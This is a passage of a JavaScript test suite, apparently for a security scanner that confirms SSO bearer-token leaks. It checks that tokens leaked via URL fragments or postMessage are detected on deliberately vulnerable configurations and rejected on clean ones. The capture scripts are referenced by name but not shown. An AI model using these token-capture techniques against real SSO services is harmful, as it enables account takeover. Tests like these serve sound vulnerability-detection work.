    assert.ok(out.counters.includes('coding_prove.cross_site_token.registered'))
    assert.equal(out.result.reasonCode, 'confirmed', dump)
    assert.match(JSON.stringify(out.result.receipt), /"vulnClass":"sso_credential_leak"/)
  }

  test('3A vulnerable: a #fragment token is admitted as an anonymous Authorization: Bearer', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    assertAdmittedBearer(await run(BEARER_NO_DEFENSES, FRAGMENT_BEARER_SCRIPT))
  })

  test('3A vulnerable: a postMessage token is admitted as an anonymous Authorization: Bearer', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    assertAdmittedBearer(await run(BEARER_NO_DEFENSES, POSTMESSAGE_BEARER_SCRIPT))
  })

  test('3A vulnerable: a token the redemption itself handed back reads the profile', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const out = await run(BEARER_NO_DEFENSES, EXCHANGED_BEARER_SCRIPT)
    assert.equal(out.result.confirmed, true, JSON.stringify(out.result, null, 2))
    assert.equal(out.app.bearerReads.count, 2, 'one authenticated read per round')
    // The broker saw the token in an answer of this run: no callback artifact was presented as a bearer.
    assert.equal(out.admitted, 0)
    assert.ok(out.counters.includes('coding_prove.browser_sso.derived_credential_confirmed'))
  })

  test('3A clean twin: a registered callback origin never hands the token cross-site (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses = { ...BEARER_NO_DEFENSES, registeredRedirectOnly: true }
    const { app, result, notes, admitted } = await run(defenses, FRAGMENT_BEARER_SCRIPT)
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.equal(notes['leaked'], 'no')
    assert.equal(app.bearerReads.count, 0)
    assert.equal(admitted, 0)
  })

  test('3A: an unregistered bearer the cross-site origin never received stays forbidden_header', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const out = await run(BEARER_NO_DEFENSES, FRAGMENT_BEARER_SCRIPT, {
      args: { present: 'forged' },
    })
    assert.equal(out.result.confirmed, false, JSON.stringify(out.result, null, 2))
    assert.equal(out.notes['leaked'], 'yes')
    assert.match(out.notes['redeemed'] ?? '', DENIED)
    assert.equal(out.app.bearerReads.count, 0)
    assert.equal(out.admitted, 0)
  })

  test('3A: a persona vault credential leaked into the callback is never registered or admitted', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses = { ...BEARER_NO_DEFENSES, tokenIsSessionId: true }
    const out = await run(defenses, FRAGMENT_BEARER_SCRIPT)
    assert.equal(out.result.confirmed, false, JSON.stringify(out.result, null, 2))
    assert.equal(out.notes['leaked'], 'yes')
    assert.match(out.notes['redeemed'] ?? '', DENIED)
    assert.equal(out.app.bearerReads.count, 0)
    assert.equal(out.admitted, 0)
    assert.ok(!out.counters.includes('coding_prove.cross_site_token.registered'))
    assert.ok(
      out.counters.includes('coding_prove.cross_site_token.refused'),
      'refused at registration',
    )
  })

  test('a non-browser_sso round never registers captured callback tokens', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const out = await run(BEARER_NO_DEFENSES, FRAGMENT_BEARER_SCRIPT, { oracle: 'browser_csrf' })
    assert.equal(out.result.confirmed, false, JSON.stringify(out.result, null, 2))
    assert.equal(out.notes['leaked'], 'yes')
    assert.match(out.notes['redeemed'] ?? '', DENIED)
    assert.equal(out.app.bearerReads.count, 0)
    assert.ok(!out.counters.some(c => c.startsWith('coding_prove.cross_site_token.')))
  })
})
